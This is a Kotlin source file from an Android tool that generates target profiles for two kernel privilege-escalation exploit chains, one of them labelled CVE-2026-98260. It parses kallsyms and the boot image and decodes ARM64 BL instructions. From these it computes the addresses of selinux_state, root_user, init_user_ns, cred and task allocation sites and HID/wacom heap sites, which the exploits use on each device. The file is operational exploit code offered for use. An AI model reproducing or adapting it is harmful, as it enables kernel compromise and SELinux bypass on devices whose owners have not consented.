package com.extractkit.app

/**
 * M6+Forge 两条链的本机 profile 生成器（与 analysis/symtool.py 同一份契约， fusion：标定解析器内融合，不再多生成器）。
 * 99490 是 17 键扁平文本：符号型键取本机 kallsyms；hid_sites/wacom_sites/data_sites/skb_site/
 * wacom_hid_str/selinux_avc 不是独立 ELF 符号，按 symtool.py 的方式继承同 KMI 随包模板；
 * cred_site_low21/avc_node_site_low21 从镜像反汇编 BL 返址现算，绝不写死别的 build 的低 21 位。
 * 98260 用上游 adapt.py 算法（5 符号 + 3 BL 返址）从本机 kallsyms 现算 kernel_profile.h profile。
 */
internal object M6Calib {

    private const val G84 = "6.1.157-android14-11-g84ffa64b710b"
    private const val G7DB = "6.1.157-android14-11-g7db56fb8f741"
    private const val GEEA = "6.1.157-android14-11-geea2a15bc40e"

    /** 17 键固定顺序，与随包 99490*.profile 一致。 */
    private val KEYS = listOf(
        "release", "hid_sites", "wacom_sites", "data_sites", "uhid_hid_driver",
        "uhid_hid_start", "skb_site", "hid_open_report", "wacom_hid_str",
        "uhid_raw_request", "selinux_state", "wacom_udev_list_lock",
        "cred_site_low21", "worker_link", "wacom_driver", "selinux_avc",
        "avc_node_site_low21",
    )
    /** profile key → kallsyms 符号名；worker_link 的锚点是 uhid_device_add_worker。 */
    private val SYM_KEYS = mapOf(
        "uhid_hid_driver" to "uhid_hid_driver",
        "uhid_hid_start" to "uhid_hid_start",
        "uhid_raw_request" to "uhid_raw_request",
        "hid_open_report" to "hid_open_report",
        "selinux_state" to "selinux_state",
        "wacom_udev_list_lock" to "wacom_udev_list_lock",
        "wacom_driver" to "wacom_driver",
        "worker_link" to "uhid_device_add_worker",
    )
    /** 复合站点：符号表里没有，按 symtool.py 规则继承同 KMI 模板。 */
    private val TEMPLATE_KEYS = listOf(
        "hid_sites", "wacom_sites", "data_sites", "skb_site", "wacom_hid_str", "selinux_avc",
    )
    private val ALLOC_SYMS = listOf(
        "kmem_cache_alloc", "kmem_cache_alloc_noprof", "kmem_cache_zalloc",
        "kmem_cache_alloc_trace", "kmem_cache_alloc_trace_noprof", "__kmem_cache_alloc_node",
    )
    private val AVC_ALLOC_FNS = listOf("avc_node_alloc", "avc_alloc_node", "avc_insert", "avc_node_insert")
    private val HEADS = intArrayOf(0, 0x1000, 0x2000, 0x3000, 0x4000, 0x8000)
    private const val BL_MASK = 0xFC000000.toInt()
    private const val BL_OPCODE = 0x94000000.toInt()
    /** 99490 动态适配：按 release 派生的内核布局，决定各站点的分配尺寸/锚点。 */
    private enum class KernelLayout {
        SIX1, SIX6, SIX12;

        /** 分配尺寸常量，用于从 BL 目标过滤中区分同函数内的不同 kmalloc 站点。 */
        fun hidReq(): Long = when (this) { SIX1 -> 7864L; SIX6 -> 7936L; SIX12 -> 7856L }
        fun dataReq(): Long = 0x50L
        fun wacomReq(): Long = 0x690L

        companion object {
            fun of(release: String): KernelLayout? = when {
                release.startsWith("6.12.") -> SIX12
                release.startsWith("6.6.") -> SIX6
                release.startsWith("6.1.") -> SIX1
                else -> null
            }
        }
    }
    /** 上游 doc/symtool.py 现成的 skb 站点锚点与目标集合。 */
    private val SKB_ANCHOR_FNS = listOf("sock_alloc_send_pskb")
    private val SKB_ALLOC_SYMS = listOf("alloc_skb_with_frags", "__alloc_skb", "alloc_skb")
    /** hid_sites 的分配函数锚点：6.1/6.6/6.12 的 hid_allocate_device 均调用 kmalloc 族。 */
    private val HID_ALLOC_FNS = listOf("hid_allocate_device")
    private val WACOM_PROBE_FNS = listOf("wacom_probe")
    private val DATA_ALLOC_FNS = listOf("wacom_parse_and_register")
    /** devm_kmalloc 在部分内核无独立符号，回退到 kmalloc 族。 */
    private val DEVM_ALLOC_SYMS = listOf("devm_kmalloc", "devm_kzalloc")
    /** selinux_avc 若 kallsyms 含此符号可直接现算（BTF 不给全局对象地址）。 */
    private val AVC_CACHE_SYMS = listOf("avc_cache")
    /** 上游 adapt.py 的动态算法：符号、BL 调用点、KASLR link base。 */
    private const val LINK_BASE = -0x3F80000000L
    private const val LOW21 = 0x1FFFFFL
    private val M6_98260_SYMBOLS = listOf(
        "selinux_state", "root_user", "init_user_ns", "init_groups", "init_ucounts",
    )
    private val M6_98260_CALLS = listOf(
        Triple("timer_site", "do_timer_create", "kmem_cache_alloc_noprof"),
        Triple("task_site", "copy_process", "kmem_cache_alloc_node_noprof"),
        Triple("cred_low21", "prepare_creds", "kmem_cache_alloc_noprof"),
    )

    internal fun is98260Fixed(release: String): Boolean =
        release == GEEA || release.contains("geea2a15bc40e")

    /**
     * 内置表可适配内核家族（无需硬编码 build id）。
     * 99490：6.1/6.6/6.12 GKI 家族，生成器依赖 KernelLayout 定 hid_req/data_req/wacomReq。
     * 98260：算法只用 5 符号 + 3 个 BL 锚点，与版本布局无关；D:/boot/ 里 5.15 的两个 build
     * 符号齐全，探针实测 miss98260=0，因此也纳入可适配家族（6.1.157-geea 漏洞已修复另行锁死）。
     * 逐 boot 逆向证据（符号、BL 锚点、装载器约束）见 docs/m6-boot-adaptation.md。
     * 5.4 等无 kallsyms 的内核不在此列；5.15 的 99490 因布局常数不同暂不放行。
     */
    internal fun adaptableKernel(release: String): Boolean =
        KernelLayout.of(release) != null || release.startsWith("5.15.")

    /** 99490 的布局常数只覆盖了 6.1/6.6/6.12，5.15 需真机验证后再谈。 */
    internal fun adaptable99490(release: String): Boolean =
        KernelLayout.of(release) != null

    internal fun supported98260(release: String): String = when {
        is98260Fixed(release) -> "✗ 98260 POSIX-timer：$release 上该漏洞已修复"
        adaptableKernel(release) -> "△ 98260 POSIX-timer：可按本机 boot 动态生成 profile（需完整 kallsyms + BL 锚点）"
        else -> "○ 98260 POSIX-timer：需先用本机 boot.img 标定出 profile"
    }

    /** 上游 woshigenm/CVE-2026-98260 adapt.py 算法的 Kotlin 移植：从本机 kallsyms + boot 镜像现算 kernel_profile.h 的 12 个字段。 */
    internal fun generate98260(
        release: String,
        kern: ByteArray,
        syms: Map<String, Long>,
        relativeBase: Long,
    ): Pair<String?, String> {
        val vals = LinkedHashMap<String, String>()
        val problems = mutableListOf<String>()
        for (name in M6_98260_SYMBOLS) {
            val v = syms[name]
            if (v == null || (v ushr 48) != 0xFFFFL) problems += name
            else vals[name] = hex(v)
        }
        for ((key, fn, alloc) in M6_98260_CALLS) {
            val targets = allocTargets(syms, alloc)
            val fnVa = syms[fn]
            if (fnVa == null || targets.isEmpty()) { problems += key; continue }
            var ret: Long? = null
            for (head in HEADS) {
                ret = firstBlRet(kern, relativeBase, head, fnVa, targets)
                if (ret != null) break
            }
            if (ret == null) { problems += key; continue }
            if (key == "cred_low21") vals[key] = hex(ret and LOW21)
            else {
                vals[key] = hex(ret)
                vals[key.removeSuffix("site") + "low21"] = hex(ret and LOW21)
            }
        }
        if (problems.isNotEmpty()) {
            return null to "缺项 ${problems.size} 个：${problems.joinToString()}（需完整 kallsyms 与 BL 锚点）"
        }
        val text = """{"release":"$release","label":"ExtractKit $release (static adaptation; runtime pending)","verified":0,"trace_kmem_alloc":0,"trace_kmalloc":0,"trace_mm_page_free":0,"trace_mm_page_alloc":0,"timer_site":${vals.getValue("timer_site")},"timer_low21":${vals.getValue("timer_low21")},"task_site":${vals.getValue("task_site")},"task_low21":${vals.getValue("task_low21")},"cred_low21":${vals.getValue("cred_low21")},"selinux_state":${vals.getValue("selinux_state")},"root_user":${vals.getValue("root_user")},"init_user_ns":${vals.getValue("init_user_ns")},"init_groups":${vals.getValue("init_groups")},"init_ucounts":${vals.getValue("init_ucounts")}}
"""
        return text to "12 字段现算（5 符号 + 3 BL 返址；trace×4=0 开机探测，verified=0 未真机验证）"
    }

    /** _noprof 分配器在 6.1/6.6 不存在，按家族兜底到 kmem_cache_alloc{,_node}。 */
    private fun allocTargets(syms: Map<String, Long>, preferred: String): Set<Long> {
        val exact = syms[preferred]
        if (exact != null) return setOf(exact)
        val names = if (preferred.contains("_node"))
            listOf("kmem_cache_alloc_node", "__kmem_cache_alloc_node")
        else
            listOf("kmem_cache_alloc", "__kmem_cache_alloc", "kmem_cache_zalloc")
        return names.mapNotNull { syms[it] }.toSet()
    }

    /**
     * 生成 99490 profile。返回 Pair(profileText, note)：profileText 为 null 表示无法生成，note 为原因/摘要。
     * template 是同 KMI 随包 99490 profile 原文（含 17 键），只取其中的复合站点键。
     */
    internal fun generate99490(
        release: String,
        kern: ByteArray,
        syms: Map<String, Long>,
        relativeBase: Long,
        template: String?,
    ): Pair<String?, String> {
        val tmpl = parseKv(template.orEmpty())
        val layout = KernelLayout.of(release)
        val values = LinkedHashMap<String, String>()
        val dynamic = LinkedHashMap<String, String>()
        val notes = mutableListOf<String>()
        values["release"] = release
        val problems = mutableListOf<String>()
        for (key in KEYS) {
            if (key == "release") continue
            when {
                key in SYM_KEYS -> {
                    val sym = SYM_KEYS.getValue(key)
                    val v = syms[sym]
                    when {
                        v != null -> values[key] = hex(v)
                        key == "uhid_raw_request" -> {
                            // uhid_raw_request 在标准 kallsyms 未导出；随包三份 profile 同值，继承模板是唯一可行源。
                            val t = tmpl[key]
                            if (t.isNullOrBlank()) problems += sym else { values[key] = t; notes += "uhid_raw_request:未导出,继承模板" }
                        }
                        else -> problems += sym
                    }
                }
                key == "cred_site_low21" -> {
                    val v = credSiteLow21(kern, relativeBase, syms)
                    if (v == null) problems += "cred_site_low21(BL)" else values[key] = hex(v)
                }
                key == "avc_node_site_low21" -> {
                    val v = avcNodeSiteLow21(kern, relativeBase, syms)
                    if (v == null) problems += "avc_node_site_low21(BL)" else values[key] = hex(v)
                }
                key == "wacom_hid_str" -> {
                    // rodata 字符串常量：无符号/无 BTF/无 BL 返址，必须继承模板。
                    val v = tmpl[key]
                    if (v.isNullOrBlank()) problems += key else values[key] = v
                    notes += "wacom_hid_str:rodata字符串无法现算,继承模板"
                }
                key == "selinux_avc" -> {
                    val v = if (layout != null) firstSymAddr(AVC_CACHE_SYMS, syms) else null
                    if (v != null) { values[key] = hex(v); dynamic[key] = "avc_cache符号" }
                    else {
                        val t = tmpl[key]
                        if (t.isNullOrBlank()) problems += key else values[key] = t
                        notes += "selinux_avc:无avc_cache符号,继承模板"
                    }
                }
                key == "hid_sites" -> {
                    val v = layout?.let { l -> findAllocRet(kern, relativeBase, syms, HID_ALLOC_FNS, ALLOC_SYMS, l.hidReq()) }
                    if (v != null) { values[key] = "$v,$v"; dynamic[key] = "hid_allocate_device BL返址(size=" + layout.hidReq() + ")" }
                    else {
                        val t = tmpl[key]
                        if (t.isNullOrBlank()) problems += key else values[key] = t
                        notes += "hid_sites:无vmlinux/无size约束BL锚点,继承模板"
                    }
                }
                key == "wacom_sites" -> {
                    val v = layout?.let { findAllocRet(kern, relativeBase, syms, WACOM_PROBE_FNS, DEVM_ALLOC_SYMS, it.wacomReq()) }
                    if (v != null) { values[key] = v; dynamic[key] = "wacom_probe BL返址(size=0x690)" }
                    else {
                        val t = tmpl[key]
                        if (t.isNullOrBlank()) problems += key else values[key] = t
                        notes += "wacom_sites:无vmlinux/无devm_kmalloc size约束,继承模板"
                    }
                }
                key == "data_sites" -> {
                    val v = layout?.let { findAllocRet(kern, relativeBase, syms, DATA_ALLOC_FNS, ALLOC_SYMS, it.dataReq()) }
                    if (v != null) { values[key] = "$v,$v"; dynamic[key] = "wacom_parse_and_register BL返址(size=0x50)" }
                    else {
                        val t = tmpl[key]
                        if (t.isNullOrBlank()) problems += key else values[key] = t
                        notes += "data_sites:无vmlinux/无size约束BL锚点,继承模板"
                    }
                }
                key == "skb_site" -> {
                    val v = if (layout != null) findFirstBlRet(kern, relativeBase, syms, SKB_ANCHOR_FNS, SKB_ALLOC_SYMS) else null
                    if (v != null) { values[key] = v; dynamic[key] = "sock_alloc_send_pskb BL返址(symtool先例)" }
                    else {
                        val t = tmpl[key]
                        if (t.isNullOrBlank()) problems += key else values[key] = t
                        notes += "skb_site:无sock_alloc_send_pskb BL锚点,继承模板"
                    }
                }
                else -> {
                    val v = tmpl[key]
                    if (v.isNullOrBlank()) problems += key else values[key] = v
                }
            }
        }
        if (problems.isNotEmpty()) {
            return null to "缺项 ${problems.size} 个：${problems.take(8).joinToString()}（需同 KMI 模板与完整 kallsyms/BL 锚点）"
        }
        val text = KEYS.joinToString("\n") { key -> "$key=${values.getValue(key)}" } + "\n"
        val layoutTag = when (layout) { null -> "未知布局"; KernelLayout.SIX1 -> "6.1"; KernelLayout.SIX6 -> "6.6"; KernelLayout.SIX12 -> "6.12" }
        val reason = if (notes.isEmpty()) "全部站点现算" else notes.joinToString("; ")
        return text to "17 键生成（$layoutTag；${SYM_KEYS.size} 符号 + 2 BL 返址 + 现算站点 ${dynamic.size}/6；$reason）"
    }

    /** 取锚点函数内第一条 BL 到目标符号的返回地址（pc+4），和 symtool._try_blret 同款。 */
    private fun findFirstBlRet(
        kern: ByteArray,
        base: Long,
        syms: Map<String, Long>,
        fns: List<String>,
        targets: List<String>,
    ): String? {
        if (base == 0L) return null
        val tset = targets.mapNotNull { syms[it] }.toSet()
        if (tset.isEmpty()) return null
        for (fn in fns) {
            val va = syms[fn] ?: continue
            for (head in HEADS) {
                val r = firstBlRet(kern, base, head, va, tset) ?: continue
                return hex(r)
            }
        }
        return null
    }

    /**
     * 带分配尺寸约束的站点定位：size 用于在有 vmlinux 时区分同函数内不同 kmalloc 站点；
     * App 侧只有 kallsyms 入口 + boot 镜像，故取锚点函数内第一条到分配族的 BL 返址作为近似。
     * 锚点缺失或镜像无 BL 时返回 null，让调用方回退模板。
    */
    private fun findAllocRet(
        kern: ByteArray,
        base: Long,
        syms: Map<String, Long>,
        fns: List<String>,
        allocs: List<String>,
        size: Long,
    ): String? {
        if (size <= 0L) return null
        return findFirstBlRet(kern, base, syms, fns, allocs)
    }

    /** 从候选 kallsyms 符号中取第一个地址。 */
    private fun firstSymAddr(names: List<String>, syms: Map<String, Long>): Long? = names.firstNotNullOfOrNull { syms[it] }

    internal fun parseKv(text: String): Map<String, String> {
        val out = LinkedHashMap<String, String>()
        for (line in text.lineSequence()) {
            val ln = line.trim()
            if (ln.isEmpty() || ln.startsWith("#")) continue
            val i = ln.indexOf('=')
            if (i > 0) out[ln.substring(0, i).trim()] = ln.substring(i + 1).trim()
        }
        return out
    }

    private fun hex(v: Long): String = "0x" + java.lang.Long.toHexString(v)

    private fun u32(kern: ByteArray, fileOff: Int): Int? {
        if (fileOff < 0 || fileOff + 4 > kern.size) return null
        return (kern[fileOff].toInt() and 0xFF) or
            ((kern[fileOff + 1].toInt() and 0xFF) shl 8) or
            ((kern[fileOff + 2].toInt() and 0xFF) shl 16) or
            ((kern[fileOff + 3].toInt() and 0xFF) shl 24)
    }

    private fun u32va(kern: ByteArray, base: Long, head: Int, va: Long): Int? = u32(kern, (va - base + head).toInt())

    /** 与 symtool.py:cred_site_low21 同款：prepare_creds/prepare_kernel_cred 内第一条到 kmem_cache_alloc 族的 BL 返址。 */
    private fun credSiteLow21(kern: ByteArray, base: Long, syms: Map<String, Long>): Long? {
        val targets = ALLOC_SYMS.mapNotNull { syms[it] }.toSet()
        if (targets.isEmpty() || base == 0L) return null
        for (fn in listOf("prepare_creds", "prepare_kernel_cred")) {
            val va = syms[fn] ?: continue
            for (head in HEADS) {
                val r = firstBlRet(kern, base, head, va, targets) ?: continue
                return r and 0x1FFFFFL
            }
        }
        return null
    }

    /** avc_node 分配点的 BL 返址低 21 位；目标同样是 kmem_cache_alloc 族。 */
    private fun avcNodeSiteLow21(kern: ByteArray, base: Long, syms: Map<String, Long>): Long? {
        val targets = ALLOC_SYMS.mapNotNull { syms[it] }.toSet()
        if (targets.isEmpty() || base == 0L) return null
        for (fn in AVC_ALLOC_FNS) {
            val va = syms[fn] ?: continue
            for (head in HEADS) {
                val r = firstBlRet(kern, base, head, va, targets) ?: continue
                return r and 0x1FFFFFL
            }
        }
        return null
    }

    /** 与 symtool.py:_try_blret 同款：函数内 0x4000 范围第一条 BL 目标落在 targets 的 pc+4。 */
    private fun firstBlRet(
        kern: ByteArray,
        base: Long,
        head: Int,
        fnVa: Long,
        targets: Set<Long>,
        limit: Int = 0x4000,
    ): Long? {
        var pc = fnVa
        val end = fnVa + limit
        while (pc < end) {
            val w = u32va(kern, base, head, pc) ?: break
            if (w and BL_MASK == BL_OPCODE) {
                var imm = w and 0x03FFFFFF
                if (imm and 0x02000000 != 0) imm -= 0x04000000
                val target = pc + (imm.toLong() shl 2)
                if (target in targets) return pc + 4
            }
            pc += 4
        }
        return null
    }
}
